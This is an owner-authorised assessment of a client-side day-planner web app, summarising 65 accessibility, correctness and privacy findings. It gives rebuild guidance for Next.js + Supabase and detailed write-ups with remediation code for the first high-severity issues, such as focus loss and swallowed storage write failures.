# Daily tasks v1 — Security, Correctness and Accessibility Assessment

**Target:** `src/index.html` · **Date:** 2026-12-10 · **Classification:** owner-authorised assessment of own code

---

## 1. Executive summary

This is a review of `src/index.html`, the complete v1 of "Daily tasks": a single-file, client-side day planner, roughly 430 lines of JavaScript in one IIFE, with no server component. It was assessed in both of its deployment modes — inside the Claude Artifacts runtime (`window.claude.use('db'|'user'|'desktop')`) and as a plain static page falling back to `localStorage`.

There is no critical remote-exploit story here, and the report does not manufacture one. The app has no server, no SQL, no HTTP client, no cookies, no `postMessage` and no URL parsing; every interpolation of user text into HTML is escaped, and the handful that are not receive only constant lookups. The real weight is elsewhere: **silent data loss, silent non-delivery of reminders, and accessibility failures on the app's only editing surface.** The app tells you "Saved." for writes that never landed, reports "Task deleted." for deletions that never reached your account, drops reminders missed while the laptop was shut with no record and no retry, and destroys keyboard focus on every selection and once a minute thereafter.

After adversarial verification of every surviving finding, the counts are **0 critical, 4 high, 23 medium, 34 low, 4 info** across 65 findings, with 1 further finding refuted outright and 4 dropped in triage. Fifteen findings were materially corrected during verification — over-stated impact, wrong examples, or wrong WCAG mapping — and those corrections are stated plainly in each section rather than quietly dropped.

The single most important sentence for the rebuild: **48 of the 65 findings CARRY into Next.js + Supabase**, because they live in date arithmetic, repeat rules, reminder firing windows, validation of untrusted fields and accessibility semantics — none of which a framework migration fixes. Only 11 are OBVIATED (mostly HTML templating and the Electron tray), and 6 are NEW-RISK obligations the rewrite creates. Four design decisions — occurrence rows with absolute timestamps delivered server-side, one zod schema per entity on both sides of every write, one mutation layer whose success toast is driven by the resolved result, and headless dialog/field primitives with `jsx-a11y` enforced in CI — close roughly half the set.

---

## 2. Scope and method

### Target

| | |
|---|---|
| File | `c:/Users/oluwanifemi.oso/Downloads/Daily Task/src/index.html` |
| SHA256 | `9faf69372cae595438097d45d9304a2ece780c0a7c121cea91fb09090541680e` |
| Size | 432 lines (one `<script>` block, L161–L430; one IIFE block `{` L162 … `}` L429) |
| Assessment date | 2026-12-10 |

### Deployment modes assessed

1. **Claude Artifacts runtime** — `window.claude.use('db')` / `use('user')` / `use('desktop')` present. Tasks persist to `db.collection('data/users/' + uid)`; the Electron bridge supplies OS notifications, a tray menu and a dock badge.
2. **Plain static page** — `window.claude` undefined, `use()` resolves `null` (L217), `desk` stays `null`, persistence falls back to `localStorage` under `dt.tasks`. No system notification path exists in this mode at all.

### Attacker models

| Model | Capability assumed |
|---|---|
| **No attacker** | Ordinary use, a transient backend outage, a closed laptop, a shared browser profile. Most of this report. |
| **Same-origin script** | A co-resident artifact on the Artifacts origin, or a browser extension content script, able to read and write `localStorage`. Capped at **medium** per the brief. |
| **Hostile record** | A crafted document already in the user's own collection. Capped at **medium**. |
| **Third-party CDN** | Compromise of or coercion at `fonts.googleapis.com`. |
| **Cross-origin page** | Framing a plain-static deployment for UI redress. |
| **Physical/shoulder** | Line of sight to a lock screen, a screen share, or earshot of the chime. |

### Method

1. **One recon pass** over the file, producing an attack-surface inventory (`docs/recon.md`).
2. **Eleven parallel specialist reviews** — a11y, authz, availability, correctness, data-integrity, dom-xss, dos, headers, i18n, ops, privacy, storage, supply-chain, type-confusion, validation — producing **126 raw findings** (`docs/findings-raw.json`).
3. **Triage and dedup** — 126 raw findings reduced to **66 unique**. 56 raw reports were absorbed as duplicates (recorded per finding under *merged from*) and 4 were dropped outright (§6).
4. **Adversarial verification of every surviving finding** — each line number and evidence quote re-checked with `grep -n` / `sed -n` against the file, and each finding's reasoning attacked on its own terms. 107 of 126 raw findings matched their claimed line exactly; the 19 misses were multi-line composites re-anchored to a single exact quote, or references to other repo files. Four pointed at `package.json` content that no longer exists — the repo has already moved to v2.0.0 for the rebuild, with the v1 manifest archived at `docs/package.v1.json`. One of those was refuted outright (DT-37); the rest were re-evidenced. **No finding in this report carries a quote that is not present in the file it names.**

Verification re-checked for this report: all 65 evidence strings resolve at their cited lines in the 432-line file; the negative claims (`no label for`, no `role="list"`, no `serviceWorker`, no `rel="manifest"`, no `Notification.requestPermission`, no `http-equiv`, no `referrerpolicy`, exactly one `aria-live`, exactly one `removeItem`) all hold.

### The gap you need to know about

**This was static and reasoning-based analysis. It was not a live test against a deployed instance.** The planned jsdom exploit-validation stage **did not run** — the assessment hit a usage limit before it executed. Consequently:

- **No finding in this report carries an executed proof-of-concept.** Every "CONFIRMED" status means *the code was read, the cited lines verified, and the causal chain traced* — not *the exploit or failure was observed running*.
- Claims that depend on browser or host behaviour rather than on the source (WebKit's list-role mapping in DT-42, Chromium's tab-throttling in DT-36, HTML-AAM's placeholder fallback in DT-02, the host's `db` rule enforcement in DT-19) are reasoned from specification and documented behaviour, and are marked where confidence is lower.
- The severity counts moved during verification. The pre-verification normalisation was 9 high / 32 medium / 21 low / 4 info; adversarial verification lowered DT-04, DT-07, DT-09, DT-22, DT-23 and several others once their impact claims were tested against the code. **The counts in this report (4/23/34/4) are the post-verification ones and are the ones to use.**

### Largest merge clusters

| Cluster | Raw reports | Merged into |
|---|---|---|
| Task content leaving the app window (OS notification, tray, dock badge, assertive live region) | 6 | DT-56 |
| "Saved." reported for writes that never landed | 4 | DT-06 |
| The ungated `del()` | 4 | DT-07 |
| `norm()`'s prototype-permeable enum guards | 4 | DT-39 |
| Unvalidated `localStorage` reads that throw at module scope | 4 | DT-21 |
| `dt.cache` not scoped to the signed-in user | 3 | DT-18 |
| Reminder window defects | 3 | DT-08 |
| Focus destroyed by wholesale `innerHTML` replacement | 3 | DT-01 |
| `desk.app.dock.setBadge` unguarded | 3 | DT-22 |
| `dt.fired` lifecycle | 3 | DT-62 |

---

## 3. What this means for the Next.js + Supabase rebuild

Read this section first. Of 65 findings, **48 CARRY**, **11 are OBVIATED**, and **6 are NEW-RISK**.

### 3.1 CARRIES — these are your rebuild requirements

These defects live in logic that will be ported. They reappear unless designed out.

| ID | Severity | What carries | Concrete instruction |
|---|---|---|---|
| DT-08 | high | Reminder firing window | Store `due_at timestamptz` per occurrence plus `delivered_at`; deliver server-side; never reason in minutes-of-day |
| DT-03 | high | Bottom sheet is an unlabelled non-modal | Use a headless Dialog primitive (Radix/React Aria); one component rendered as sheet below 860px and side panel above |
| DT-06 | high | "Saved." before the write resolves | Drive the success toast from the mutation's `onSuccess`, never from the call site |
| DT-02 | medium | Unlabelled free-text fields | Build on a `<Field label>` primitive; make `jsx-a11y/label-has-associated-control` a CI error |
| DT-04 | medium | Delete confirm with no role, no announcement, no focus | AlertDialog primitive with initial focus on cancel; add soft delete (`deleted_at`) + undo toast |
| DT-05 | medium | Focus ring invisible on inverted surfaces | Define `--ring` per surface, not one global token; unit-test contrast over the token table |
| DT-07 | medium | Mutation bypassing the readiness gate | One typed mutation layer; RLS as the backstop; delete is a server round-trip whose result drives the toast |
| DT-09 | medium | Cache discarded on fallback; sample day gated on `!tasks.length` | One cache for optimistic paint and offline fallback; gate onboarding on "server returned zero rows" |
| DT-10 | medium | Row is a focusable `<li>` acting as a button | `<li>` containing a real `<button>` + real checkbox; never a click handler on the container |
| DT-11 | medium | Nothing announced on navigation or mode change | One app-level polite region + `announce()`; keep sync state in it |
| DT-12 | medium | `disabled` on a focused control | Use `aria-disabled` for controls that can be focused while inert |
| DT-14 | medium | 1.16:1 field borders | Dedicated `--field-line` token at ≥3:1 against `--card` in **both** schemes |
| DT-16 | medium | Validation error signalled by a placeholder swap | zod + react-hook-form with a field-error component emitting id/`aria-describedby`/`aria-invalid` |
| DT-18 | medium | Unscoped persisted cache | Namespace every persister by `session.user.id`; clear on `onAuthStateChange` SIGNED_OUT; do not hydrate before session resolves |
| DT-20 | medium | Auth failure conflated with network drop | Branch on the error code; `refreshSession()` once, then sign out — never fall back to a writable local store |
| DT-21 | medium | Unvalidated persisted JSON throwing at module scope | Parse every persisted blob through zod `.catch(fallback)`; version it; error boundary with "clear local data" |
| DT-24 | medium | Delivered-flag written before delivery | Write `delivered_at` only on confirmed delivery; keep an undelivered queue |
| DT-25 | medium | No deadline on a remote fetch | `AbortSignal.timeout()` on every call; never a loading state that gates writes with no deadline |
| DT-26 | medium | Corrupt store indistinguishable from first run | On parse failure move the raw value to `<key>.corrupt.<ts>`; never let the next write clobber it |
| DT-27 | medium | Snooze held in memory | `snoozed_until timestamptz` on the occurrence, or a `reminder_deferrals` table |
| DT-30 | medium | Optimistic update with no rollback | Every mutation gets `onMutate`/`onError` restore/`onSettled` invalidate; zero rows returned means "deleted elsewhere" |
| DT-31 | medium | Normalize-on-read + full write-back | Column types + CHECK constraints as the validator; UPDATE changed columns only; `jsonb` escape hatch + `updated_at` |
| DT-32 | medium | Last-write-wins concurrency | `updated_at` trigger + conditional `update … where updated_at = $2`; zero rows means conflict |
| DT-34 | medium | Completions as a truncated array | `task_completions(task_id, day, completed_at, primary key (task_id, day))` — **store completions as rows keyed by date, not a truncated array** |
| DT-39 | medium | Enum guards as bare object lookups | `z.enum([...])` + Postgres enum/CHECK; never a bare object index as a membership test |
| DT-13 | low | Icon-only metadata via `title` | `<Icon label>` component emitting `aria-hidden` SVG + visually-hidden text |
| DT-15 | low | One assertive region holding interactive controls | Two regions: polite ephemeral for confirmations, persistent non-dismissing surface for reminders |
| DT-17 | low | Pending focus token outside its consuming path | Tie focus restore to the state transition in a keyed `useEffect` from `onSuccess` |
| DT-23 | low | Uncapped reminder fan-out | Server-side rate limit; coalesce due occurrences into one push; batch the delivery UPDATE |
| DT-28 | low | Ledger keyed on mutable fields | `reminder_deliveries(task_id, occurrence_date)` with a unique constraint; re-arm only when the new due instant is future |
| DT-29 | low | View jumps to a date the task does not occur on | One `firstOccurrenceOnOrAfter(rule, date)` shared by the view-jump and the occurrence generator |
| DT-33 | low | Create and edit validate differently | One zod schema, `.partial()` for patches, used client **and** server; CHECK constraints behind it |
| DT-35 | low | No CSP | Nonce-based `script-src` in `next.config.js`; `connect-src` limited to the Supabase URL + wss; report-only rollout first |
| DT-40 | low | Regex test that coerces, store that does not | `z.string()` before `.regex()`; Postgres `time`/`date` column types |
| DT-42 | low | `list-style:none` strips list role in WebKit | `role="list"` on the list component; axe assertion in the test suite |
| DT-43 | low | Label mutated by DOM surgery | Derive the label from state **and** announce the change |
| DT-44 | low | Count inside the heading; non-heading section labels | Move counts out of headings; real heading elements; assert computed accessible names in tests |
| DT-45 | low | `new Date(y, m-1, d)` two-digit-year mapping | date-fns/Temporal or Postgres `date`; zod/CHECK year range bound |
| DT-46 | low | Demo data indistinguishable from real at the delivery layer | Never create push-eligible rows for a client-side preview |
| DT-49 | low | No size budget on read | `varchar(n)`/CHECK + shared zod; paginate or date-range the query |
| DT-51 | low | Framable | `frame-ancestors 'none'` + `X-Frame-Options: DENY` in `next.config.js` |
| DT-52 | low | Hardcoded locale, clock and work week | `timezone`, `locale`, `hour_cycle`, `work_week` as profile columns; repeat rule as RRULE data, not `getDay()` arithmetic |
| DT-53 | low | Control syntax in notification bodies | Pass user text only in its own field; strip control chars at the schema boundary |
| DT-54 | low | Permission probed once, never re-checked | Re-read `Notification.permission` on visibilitychange; verify the stored subscription with `getSubscription()`; prune 404/410 |
| DT-61 | low | Client-writable suppression state | `reminder_deliveries` rows written by the sending job, protected by RLS; client cache advisory only |
| DT-63 | info | Complementary landmark named for one of four states | Derive the panel name from the current mode; form gets its own heading |
| DT-64 | info | Escape discards a dirty form | Intercept `onEscapeKeyDown` when `formState.isDirty`; persist a draft |
| DT-65 | info | Day rollover and the 23:30 clamp | Unit-test "day rollover while open" and "default time at 23:31–23:59" |

### 3.2 NEW-RISK — new obligations the rewrite creates

| ID | Severity | What changes | What you must build |
|---|---|---|---|
| DT-19 | low | **The tenant boundary moves from a client-built path to Postgres RLS.** Today `col = db.collection('data/users/' + uid)` is a convenience and the host enforces isolation. In Supabase, nothing enforces it unless you write it. | RLS enabled on every table; `using (auth.uid() = user_id)` plus a matching `with check` on INSERT/UPDATE; `user_id` as a `default auth.uid()` column, never client-sent; no service-role key in the browser; **a test that signs in as A and asserts a select/update against B's row returns zero rows** — RLS gaps are silent by construction |
| DT-36 | medium | **Web Push adds a subscription store and a server-side scheduler.** The foreground `setInterval(tick, 15000)` is replaced by infrastructure that did not exist. | Service worker + Web Push (the repo already has a `keys:vapid` script and `web-push`); per-user/per-device subscription rows; pg_cron or a scheduled Edge Function selecting due occurrences. VAPID private key in server env only, never `NEXT_PUBLIC_*`; prune 404/410 subscriptions; make the scheduler idempotent so a retry does not double-send; tie `requestPermission()` to a real user gesture |
| DT-56 | low | **Push payloads transit a third-party service** (FCM/Mozilla/Apple). Today task text never leaves the device except through the host's own `db`. | Send an opaque notification id in the push payload and have the service worker fetch display text from your API on `push`, so task text never leaves the origin; a per-user "hide content on lock screen" preference the server honours; do not log notification bodies server-side |
| DT-57 | low | **Hosted data creates deletion and export duties** the local-only v1 never had. | A real account-deletion path that removes rows, not just the auth user; a data export; a documented retention position; encryption at rest; sign-out clears persisted caches **and** service-worker caches |
| DT-58 | low | **Normalising completions removes the accidental 60-entry cap, making retention unbounded.** | An explicit retention window enforced by a scheduled delete; a per-task "clear history" action; completions in the export and in the `on delete cascade` from tasks and from the user |
| DT-59 | low | **The browser notification prompt is one-shot** — a denial is effectively permanent and cannot be re-asked. The Electron `['notifications','menu-bar']` bundling disappears, but consent hazards do not. | Never call `requestPermission()` on load or behind a mislabelled control; gate it on an explicit "Enable reminders" action that explains what will be shown and where; keep a separate revocable push-subscription setting so turning reminders off does not require revoking a browser permission the user cannot easily restore |

### 3.3 OBVIATED — gone for free, listed so nobody re-litigates them

| ID | Severity | Why it disappears |
|---|---|---|
| DT-01 | high | React keyed reconciliation preserves the DOM node across re-render, so `key={task.id}` keeps focus. *(Caveat: the per-minute clock still needs a `useNow()` hook scoped to the time strings, and selection/sheet focus still needs explicit management — see DT-03.)* |
| DT-22 | low | The Electron dock/tray surface goes with the rewrite |
| DT-38 | low | `next/font/google` self-hosts at build time; the third-party CSS origin disappears, taking the SRI question with it |
| DT-41 | low | Postgres `uuid` PKs mean an id can never be `constructor`; use `Map` for data-keyed bookkeeping regardless |
| DT-47 | low | Tray goes away; `confirmingDeleteId` instead of a boolean makes the class unrepresentable |
| DT-48 | low | JSX escapes interpolated text by construction (provided `dangerouslySetInnerHTML` is banned) |
| DT-50 | low | React batches updates; PostgREST updates a single row. *(Caveat: re-carries verbatim if you keep a whole-blob localStorage mirror for offline.)* |
| DT-55 | low | A Next.js app **is** a plain web deployment, so the "Open in the Claude desktop app" dead end disappears |
| DT-60 | low | `next/font/google` emits zero runtime requests to Google. **Already done** — `app/layout.tsx` imports `Inter, Space_Grotesk` from `next/font/google` |
| DT-62 | low | The `localStorage` ledger disappears once delivery state lives in Postgres; carry forward only the namespacing habit |
| DT-66 | info | JSX never interpolates into raw attribute syntax; the escaper's contract gap cannot be reintroduced without `dangerouslySetInnerHTML` |

### 3.4 Highest-leverage decisions

Four design decisions close roughly half the set.

1. **Model occurrences and deliveries as rows with absolute timestamps and a stored user timezone, delivered server-side.** Closes DT-08, DT-23, DT-24, DT-27, DT-28, DT-36, DT-61 and most of DT-52.
2. **One zod schema per entity, used on both sides of every write, backed by real Postgres column types, enums and CHECK constraints.** Closes DT-31, DT-33, DT-39, DT-40, DT-49 and the storage half of DT-21.
3. **One mutation layer with optimistic-update rollback, where the success toast is driven by the resolved result.** Closes DT-06, DT-07, DT-26 and DT-30.
4. **Headless dialog/field primitives plus `jsx-a11y` as a required CI check.** Closes DT-02, DT-03, DT-04, DT-10, DT-16 and DT-64.

The accessibility findings deserve particular attention: 19 raw reports, 16 after merging, the largest CARRIES block, and the one category a framework migration does nothing for on its own.

---

## 4. Severity summary

0 critical · **4 high** · **23 medium** · **34 low** · **4 info** = 65 findings. Plus 1 refuted (DT-37) and 4 dropped in triage (§6).

| ID | Title | Severity | Category | Status | Rewrite |
|---|---|---|---|---|---|
| DT-01 | `innerHTML` replacement destroys keyboard focus on every selection and once a minute | high | a11y | CONFIRMED | OBVIATED |
| DT-03 | Bottom sheet is a modal with no dialog role, no focus move, trap, return or inert background | high | a11y | CONFIRMED | CARRIES |
| DT-06 | `localStorage` write failures swallowed; UI reports "Saved." for data never written | high | correctness | CONFIRMED | CARRIES |
| DT-08 | Reminder firing is a minute-of-day window: cross-midnight leads never fire, missed ones dropped | high | correctness | DISPUTED | CARRIES |
| DT-02 | Title and Details controls have no programmatic label | medium | a11y | DISPUTED | CARRIES |
| DT-04 | Delete confirmation never announced; destroys the focus of the button that opened it | medium | a11y | CONFIRMED | CARRIES |
| DT-05 | Focus indicator invisible on every toast button | medium | a11y | CONFIRMED | CARRIES |
| DT-07 | `del()` skips the `canEdit()` gate: false success, no account write, cross-sphere dump | medium | correctness | CONFIRMED | CARRIES |
| DT-09 | `goLocal()` discards the cached real tasks it already rendered | medium | correctness | DISPUTED | CARRIES |
| DT-10 | Task row is a focusable `<li>` acting as a button with a button nested inside | medium | a11y | CONFIRMED | CARRIES |
| DT-11 | Day navigation, progress, status and "next up" all change silently | medium | a11y | CONFIRMED | CARRIES |
| DT-12 | The Today button is disabled while it still holds focus | medium | a11y | CONFIRMED | CARRIES |
| DT-14 | Form controls have 1.08–1.25:1 boundary contrast | medium | a11y | CONFIRMED | CARRIES |
| DT-16 | Empty-title error signalled only by swapping the placeholder | medium | a11y | CONFIRMED | CARRIES |
| DT-18 | Account-scoped data cached to an unscoped, never-cleared `localStorage` key | medium | authz | CONFIRMED | CARRIES |
| DT-20 | `onSnapshot` error handler discards the error; authz failure downgrades to local writes | medium | authz | CONFIRMED | CARRIES |
| DT-21 | Unvalidated `localStorage` JSON throws at module scope, killing every handler and `boot()` | medium | availability | CONFIRMED | CARRIES |
| DT-24 | The 3-toast cap destroys reminders already marked fired, and deletes save-failure notices | medium | availability | CONFIRMED | CARRIES |
| DT-25 | Boot timeout only changes text: an unresponsive host leaves the app permanently read-only | medium | availability | CONFIRMED | CARRIES |
| DT-26 | `LS()` maps corrupt JSON to null, so a damaged store looks like a first run | medium | correctness | CONFIRMED | CARRIES |
| DT-27 | Snoozing a reminder destroys it: snoozes in memory, fired ledger persisted | medium | correctness | CONFIRMED | CARRIES |
| DT-30 | Optimistic UI with no reconciliation: "Saved." for vanished tasks and rejected writes | medium | correctness | CONFIRMED | CARRIES |
| DT-31 | Normalize-on-read plus write-back makes every silent coercion a permanent rewrite | medium | data-integrity | CONFIRMED | CARRIES |
| DT-32 | Whole-document `set()` with no version, transaction or merge | medium | data-integrity | CONFIRMED | CARRIES |
| DT-34 | Completion history truncated to 60 insertions, silently and out of date order | medium | data-integrity | CONFIRMED | CARRIES |
| DT-36 | No service worker, no manifest: reminders exist only while the tab is open | medium | ops | CONFIRMED | NEW-RISK |
| DT-39 | `norm()`'s enum guards are bare object lookups; `Object.prototype` keys pass validation | medium | validation | CONFIRMED | CARRIES |
| DT-13 | Reminder and repeat indicators conveyed only by `title` on a generic span | low | a11y | DISPUTED | CARRIES |
| DT-15 | Toast container is assertive and holds interactive controls removed by overflow | low | a11y | DISPUTED | CARRIES |
| DT-17 | Stale `refocus` flag steals focus to a checkbox after a blocked toggle | low | a11y | DISPUTED | CARRIES |
| DT-19 | Tenant collection path built by unvalidated string concatenation | low | authz | DISPUTED | NEW-RISK |
| DT-22 | Unguarded `desk.app.dock.setBadge` throws out of `render()` | low | availability | DISPUTED | OBVIATED |
| DT-23 | Reminder fan-out uncapped; fired ledger re-serialised inside the loop | low | availability | DISPUTED | CARRIES |
| DT-28 | Editing a task's time or reminder re-fires an already-delivered reminder | low | correctness | CONFIRMED | CARRIES |
| DT-29 | Weekday-repeating task with a weekend start lands on a day it does not appear | low | correctness | CONFIRMED | CARRIES |
| DT-33 | The edit path uses `Object.assign()` and bypasses `norm()` entirely | low | data-integrity | CONFIRMED | CARRIES |
| DT-35 | No CSP on the shipped page; the only policy is a localhost dev-server header | low | headers | CONFIRMED | CARRIES |
| DT-38 | Third-party font CSS can exfiltrate task titles via attribute selectors | low | supply-chain | DISPUTED | OBVIATED |
| DT-40 | `norm()` regex-validates time but stores the raw value: an array becomes a ghost task | low | validation | DISPUTED | CARRIES |
| DT-41 | `chain()` indexes a bare object by task id | low | validation | CONFIRMED | OBVIATED |
| DT-42 | `list-style:none` strips list semantics in WebKit with no `role="list"` | low | a11y | CONFIRMED | CARRIES |
| DT-43 | The Date field's accessible name is silently mutated by rewriting a text node | low | a11y | CONFIRMED | CARRIES |
| DT-44 | Group headings concatenate the done-count; panel section headings are `<p>` | low | a11y | DISPUTED | CARRIES |
| DT-45 | `fromYmd` applies the legacy two-digit-year mapping | low | correctness | CONFIRMED | CARRIES |
| DT-46 | The sample day fires real pop-ups and OS notifications | low | correctness | CONFIRMED | CARRIES |
| DT-47 | Tray-menu selection does not clear `confirmDel`, retargeting the confirmation | low | correctness | CONFIRMED | OBVIATED |
| DT-48 | `fmtT(t.time)` interpolated unescaped into the details panel | low | dom-xss | CONFIRMED | OBVIATED |
| DT-49 | `norm()` applies no size budget: every render and tray sync is O(corpus) | low | dos | CONFIRMED | CARRIES |
| DT-50 | Every local-mode mutation re-serialises the entire corpus; `render()` has no coalescing | low | dos | CONFIRMED | OBVIATED |
| DT-51 | A static page cannot set `frame-ancestors`, leaving static deployments framable | low | headers | DISPUTED | CARRIES |
| DT-52 | Locale, clock format and the work week are all hardcoded | low | i18n | CONFIRMED | CARRIES |
| DT-53 | Raw title and details passed into OS notification body and native tray labels | low | notification-integrity | CONFIRMED | CARRIES |
| DT-54 | Permission probed once, never re-checked; a failed probe disables the permission UI | low | ops | DISPUTED | CARRIES |
| DT-55 | Static deployments are told to "Open in the Claude desktop app" | low | ops | CONFIRMED | OBVIATED |
| DT-56 | Task content published outside the app window with no sensitivity control | low | privacy | CONFIRMED | NEW-RISK |
| DT-57 | Full corpus in cleartext `localStorage`, duplicated, never cleared, no export | low | privacy | CONFIRMED | NEW-RISK |
| DT-58 | Completion history retained with no retention control | low | privacy | CONFIRMED | NEW-RISK |
| DT-59 | Tray permission bundled into a prompt labelled only "Turn on pop-up reminders" | low | privacy | CONFIRMED | NEW-RISK |
| DT-60 | Font CDN is a render-blocking dependency disclosing IP, UA and app-open timing | low | privacy | CONFIRMED | OBVIATED |
| DT-61 | `dt.fired` is unauthenticated suppression state; pre-seeding disables reminders | low | storage | CONFIRMED | CARRIES |
| DT-62 | `dt.fired` cleanup is unreachable under normal use and deletes by an unowned prefix | low | storage | CONFIRMED | OBVIATED |
| DT-63 | The new-task form lives in a complementary landmark named "Task details" | info | a11y | CONFIRMED | CARRIES |
| DT-64 | Escape discards an in-progress form without warning or focus restoration | info | a11y | CONFIRMED | CARRIES |
| DT-65 | Clock-boundary edge cases: midnight "Yesterday", and a past time proposed after 23:30 | info | correctness | DISPUTED | CARRIES |
| DT-66 | `esc()` omits the backtick and `=` | info | dom-xss | DISPUTED | OBVIATED |

**Status key.** CONFIRMED (50) — evidence verified and the causal chain traced intact. DISPUTED (15) — the defect is real but the original write-up over-stated impact, used a wrong example, or mapped the wrong standard; the correction is stated in each section under *Correction*. No status here means an exploit was executed (see §2, §8).

---

## 5. Findings

Ordered by severity, then id. Every location is `src/index.html` unless stated.

---

### HIGH

---

#### DT-01 — Wholesale `innerHTML` replacement destroys keyboard focus on every selection and once a minute

| | |
|---|---|
| **Severity** | High |
| **Category** | a11y |
| **WCAG** | 2.4.3 Focus Order (A); 2.2.2 Pause, Stop, Hide (A) |
| **Location** | `src/index.html:281` |
| **Status** | CONFIRMED |
| **Rewrite class** | OBVIATED |

```js
$('#list').innerHTML=list.length?G.map(([n,f])=>{const g=list.filter(f);return g.length?`<section class="grp"><h3>${n}<span>${g.filter(t=>isDone(t,view)).length} of ${g.length} done</span></h3><ul>${g.map(item).join('')}</ul></section>`:''}).join('')
```

**Description.** Task rows are `<li tabindex="0">` (L280) rendered by replacing `#list.innerHTML` wholesale. Selecting a row calls `render()` (L400), which detaches the very node the user is standing on; focus falls back to `<body>`. The same happens via `renderPanel()` for `#panel` (L292). `render()` is also called on each wall-clock minute boundary from `tick()` (L324, `if(nm!==lastMin){lastMin=nm;if(!editing)render()}`), driven by `setInterval(tick,15000)` at L427 — so focus, text selection and panel scroll position are destroyed once a minute for as long as the tab is open. The only restoration is the single-purpose `refocus` hook at L284, set in exactly one place (L399, the toggle path).

**Attack path.** None required — this is the normal interaction path.

**Impact.** Every list interaction costs a keyboard or screen-reader user a full re-traverse of the page, and any interaction lasting longer than a minute is interrupted with no way to pause it.

**Correction.** One scope narrowing: the minute tick is gated by `if(!editing)`, so an open add/edit form is **not** destroyed mid-typing. The per-minute wipe hits list focus, list text selection and detail-panel scroll — not form state. Also: on any day other than today the per-minute render is pure waste, since the only time-dependent string (`#nextup`, L274–275) is computed only when `diff===0`.

**Remediation.** The v1 fix is three lines, not a reconciler: widen the existing `refocus` idiom from the `.chk` button to the row itself, and gate the tick.

```js
// L324 — only re-render when the clock actually affects what is on screen
if(nm!==lastMin){lastMin=nm;if(!editing&&view===ymd(now)&&document.visibilityState==='visible')render()}

// L284 — restore the row, not only the toggle button
if(refocus){const el=document.querySelector(`.task[data-id="${CSS.escape(refocus)}"]`);if(el)el.focus();refocus=null}
```

**Rewrite note.** React keyed reconciliation removes the root cause: `key={task.id}` keeps the DOM node across re-render, so focus survives. Two things still need deliberate work: the per-minute clock update belongs in a `useNow()` hook that re-renders only the time-dependent strings, and selection/sheet open-close still needs explicit focus management (DT-03).

**Merged from** (3 raw reports): a11y ×2, correctness.

---

#### DT-03 — Bottom-sheet panel is a modal with no dialog role, no focus move, no focus trap, no focus return and a non-inert background

| | |
|---|---|
| **Severity** | High |
| **Category** | a11y |
| **WCAG** | 4.1.2 Name, Role, Value (A); 2.4.3 Focus Order (A); 2.4.11 Focus Not Obscured (AA) |
| **Location** | `src/index.html:132` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```css
#panel{position:fixed;left:0;right:0;bottom:0;top:auto;z-index:30;max-height:88vh;overflow:auto;border-radius:22px 22px 0 0;transform:translateY(105%);visibility:hidden
```

**Description.** Under 860px the panel becomes a fixed bottom sheet over a 35%-black scrim (`#scrim.on`, same media query) — visually and behaviourally a modal. It is exposed as `role="complementary"` via `<aside id="panel" aria-label="Task details">` (L141) with no `role="dialog"` and no `aria-modal`. `openSheet()` (L259) adds two classes and nothing else: focus is never moved into the sheet, never trapped, and never returned to the trigger on close (L260, L405). The background `<main>` is not made inert, so Tab walks straight out of the sheet into content hidden behind the scrim. The only focus move into the panel is the `setTimeout(...,30)` title focus at L308, which is explicitly skipped on narrow viewports (`if(i&&!narrow())i.focus()`) — i.e. skipped exactly when the panel is modal.

**Attack path.** None required.

**Impact.** The sheet is the only surface for reading details, editing and deleting. For keyboard and AT users on mobile widths it is undiscoverable when opened and disorienting when closed.

**Correction.** Two claims in the original write-up are wrong and are withdrawn. (1) "The only focus move anywhere is L308" — two others exist: L251 `f.t_title.focus()` on empty-title submit, and L284's `refocus` restore, which does return focus to the toggled checkbox after a completion toggle. (2) The sheet is **not** unexitable or a keyboard trap: L425 handles Escape, the `.close` button is made visible by the same media query, and `<aside id=panel>` sits immediately after the list `<section>` in DOM order, so Tab does reach it. The defect is disorientation and a 4.1.2/2.4.3 failure, not a dead end.

**Remediation.** Render the narrow-viewport panel as a real dialog: `role="dialog" aria-modal="true"` with an accessible name, move focus to the dialog or its heading on open, trap Tab inside it, mark the rest of the document `inert`, and restore focus to the invoking row on close. **The fix must be media-query-aware** — applying dialog semantics unconditionally would be wrong for the sticky desktop panel.

```js
function openSheet(){
  if(!narrow())return;
  lastTrigger=document.activeElement;
  const p=$('#panel');
  p.setAttribute('role','dialog');p.setAttribute('aria-modal','true');
  p.classList.add('open');$('#scrim').classList.add('on');
  $('main').inert=true;
  (p.querySelector('h2')||p).focus();
}
function closeSheet(){
  const p=$('#panel');
  p.removeAttribute('role');p.removeAttribute('aria-modal');
  p.classList.remove('open');$('#scrim').classList.remove('on');
  $('main').inert=false;
  if(lastTrigger&&lastTrigger.isConnected)lastTrigger.focus();
}
```

**Rewrite note.** The sheet ports as-is unless designed out. Use a headless dialog primitive (Radix `Dialog` / React Aria `Modal`) rather than a CSS-only sheet — those supply role, `aria-modal`, focus trap, focus return, scroll lock and Escape handling in one. Render the same component as a sticky side panel above 860px and as a Dialog below it; do not fork the markup.

---

#### DT-06 — `localStorage` write failures are swallowed and the UI reports "Saved." for data that was never written

| | |
|---|---|
| **Severity** | High |
| **Category** | correctness |
| **CWE** | CWE-390: Detection of Error Condition Without Action |
| **Location** | `src/index.html:170` |
| **Status** | CONFIRMED |
| **Rewrite class** | CARRIES |

```js
const LSset=(k,v)=>{try{localStorage.setItem(k,JSON.stringify(v))}catch(e){}};
```

**Description.** `LSset` is the only `localStorage` write path and its catch block is empty — no return value, no flag, no user signal. In `local` mode it **is** the persistence mechanism: `persist()` and `unpersist()` (L214–215) both fall through to `LSset('dt.tasks',tasks)`. `save()` then calls `flash('Saved.')` unconditionally at L256. `QuotaExceededError` (the ~5 MiB per-origin budget, shared with every other artifact on the origin), storage disabled by policy, and partitioned or blocked storage contexts all land in that empty catch. The author clearly anticipated quota failure — `failMsg()` at L212 has a dedicated `'Storage is full. Delete some tasks to add more.'` branch — but that path is wired only to the db write chain (L213), never to the `localStorage` branch. Deletions are equally silent.

**Attack path.** None required. A same-origin script can also deliberately exhaust the shared origin quota to force the condition.

**Impact.** Silent, unrecoverable loss of the user's data with an explicit false confirmation that it was saved — the worst failure mode for a planner. In the degraded path reached at L226 ("Saved in this browser only") every edit for an entire session can be lost while the UI confirms each one.

